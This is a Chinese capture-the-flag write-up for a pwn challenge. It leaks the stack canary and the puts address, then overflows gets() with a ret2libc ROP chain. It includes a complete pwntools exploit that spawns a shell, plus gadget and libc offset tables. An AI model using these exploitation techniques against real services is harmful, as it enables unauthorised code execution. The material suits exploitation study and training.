# grade — canary 泄露 + ret2libc

> 班超 pwn 第三题　远程 `HOST:PORT`
> flag：`flag{***}`
> 题目附带 `libc.so.6`（Debian GLIBC 2.36）

---

## 1. 保护

```
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found     ← 有 canary
NX:       enabled
PIE:      No PIE (0x400000)
Debuginfo: Yes
```

---

## 2. 程序逻辑

菜单：

```
1. 查看最近一次成绩   show_record     0x4011bb
2. 提交复核           submit_review   0x401233   ← ★ gets 栈溢出
3. 离开
```

### main

```c
int main() {
    setvbuf(stdout, 0, 2, 0);
    puts("========================================");
    puts("        教务处 · 成绩单");
    puts("========================================");
    puts("请选择操作。");
    printf("维保信息：puts = %p\n", puts);     // ★★★ 白送 puts 地址
    while (1) {
        puts("1. 查看最近一次成绩");
        puts("2. 提交复核");
        puts("3. 离开");
        printf("请选择操作：");
        fflush(stdout);
        fgets(line, 16, stdin);
        choice = atoi(line);
        if (choice == 3) { puts("再见。"); return; }
        if (choice == 1) show_record();
        else if (choice == 2) submit_review();
        else puts("无效操作。");
    }
}
```

### show_record（泄露 canary）

```c
void show_record() {
    char record[64];
    memset(record, 'A', 64);
    puts("最近一次成绩记录：");
    write(1, record, 0x80);      // ★★★ 把栈上 0x80 字节全打出来
    puts("。");
}
```

`record[64]` 在 `rbp-0x50`，canary 在 `rbp-0x08` → **canary 在泄露数据偏移 0x48（72）处**。

### submit_review（栈溢出）

```c
void submit_review() {
    char note[64];
    puts("请输入复核说明：");
    gets(note);                  // ★★★ gets 无长度限制
    puts("复核已提交。");
}
```

偏移同样是 **0x48 到 canary**。

### print_flag

题目里没有后门，需要 ret2libc 拿 shell 后读 flag。

---

## 3. 利用思路

**两个白送的泄露：**

1. `printf("维保信息：puts = %p\n", puts)` → 直接给 puts 真实地址 → 算 libc base；
2. 选项 1 的 `write(1, record, 0x80)` → 溢出读到 **canary**（偏移 0x48）。

**然后：**

```
选项 2 → gets(note) 溢出：
  A*0x48 + p64(canary) + p64(0) + p64(ret) + p64(pop_rdi) + p64("/bin/sh") + p64(system)
```

---

## 4. 完整 exp（跑通）

```python
from pwn import *
context(arch='amd64', os='linux')

elf = ELF('./grade')
libc = ELF('./libc.so.6')
POP_RDI = 0x4011b6
RET = 0x401016
MENU = '请选择操作：'.encode()

p = remote('HOST:PORT', 8097)

# ① 白送 puts 泄露 → libc base
p.recvuntil(b'puts = 0x')
puts_leak = int(p.recvuntil(b'\n', drop=True), 16)

# ② libc 基址 = 泄露的真实地址 - puts 文件偏移
#    设置后 libc.sym['system'] / libc.search() 自动变成 base+偏移
libc.address = puts_leak - libc.sym['puts']

# ③ 选项 1 泄露 canary（偏移 0x48）
p.sendlineafter(MENU, b'1')
p.recvuntil('最近一次成绩记录：\n'.encode())    # 注意 puts 自带换行
canary = u64(p.recv(0x80)[0x48:0x50])

# ④ 选项 2 gets 溢出 → ret2libc
payload  = b'A' * 0x48 + p64(canary) + p64(0)   # 0 是 saved rbp 占位
payload += p64(RET) + p64(POP_RDI) + p64(next(libc.search(b'/bin/sh'))) + p64(libc.sym['system'])

p.sendlineafter(MENU, b'2')
p.sendlineafter('请输入复核说明：'.encode(), payload)
p.sendline(b'cat /flag*')
p.interactive()
```

实测输出：`flag{***}`

---

## 5. 关键细节（这题最容易错的地方）

| 点 | 说明 |
|---|---|
| **canary 偏移** | `record[64]` 在 `rbp-0x50`，canary 在 `rbp-8` → 偏移 **0x48** |
| **`puts` 多打换行** | `recvuntil('最近一次成绩记录：')` 之后还剩一个 `\n`，先吞掉再算偏移，否则 canary 整体错 1 字节 |
| **ret 对齐** | payload 里必须补一个 `ret`（`0x401016`），实测 n_ret=0 崩、n_ret=1 通（16 字节栈对齐） |
| **p64(0)** | saved rbp 占位，`leave` 会 pop 它，值随意但位置不能少 |
| **libc base 只在第 ① 步算一次** | `libc.address` 设置后，再拿 `libc.sym` 算 base 会重复加，得到错误值 |

---

## 6. 关键地址

| 符号 | 地址 / 偏移 |
|---|---|
| `POP_RDI` (`pop rdi; ret`) | `0x4011b6` |
| `RET` | `0x401016` |
| `puts` PLT | `0x4010c0` |
| `puts` GOT | `0x403fd8` |
| canary 偏移 | `0x48` |
| libc `puts` 偏移 | `0x77980` |
| libc `system` 偏移 | `0x4c490` |
| libc `/bin/sh` 偏移 | `0x197031` |

---

## 7. 踩坑

| 现象 | 原因 | 解决 |
|---|---|---|
| `*** stack smashing detected ***` | canary 错（偏移错 / 没泄露） | 偏移 0x48，注意 puts 换行 |
| 拿到 shell 前崩 | ROP 链没对齐 | 加一个 `p64(RET)` |
| 地址全是 0x4c490 这种偏移 | 没设 `libc.address` 就用 `libc.sym` | 先算 base 再赋值 |
| 程序卡住 | 没发换行 / 提示串不对 | 用 `sendlineafter('...'.encode(), ...)` |
